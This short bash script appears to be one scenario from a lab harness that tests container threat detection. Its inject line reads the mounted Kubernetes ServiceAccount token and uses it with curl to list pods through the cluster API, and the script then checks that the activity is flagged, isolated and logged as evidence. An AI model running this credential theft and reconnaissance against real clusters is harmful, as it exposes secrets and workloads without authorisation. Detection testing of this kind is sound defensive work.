#!/usr/bin/env bash
# Scenario 5: Kubernetes API recon with the mounted ServiceAccount token
# (MITRE T1613 / T1552.007). LAB ONLY.
# The injected command reads the SA token and queries the API server, which trips
# "Contact K8S API Server From Container".
set -euo pipefail
cd "$(dirname "$0")" && . ./lib.sh

attack() {
  log "listing pods via the mounted ServiceAccount token"
  inject 'TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/vuln-app/pods'
}

run_scenario 5 "Kubernetes API recon with SA token" "Contact K8S API Server From Container" attack \
  KestrelFlagged KestrelIsolated KestrelEvidenceCollected
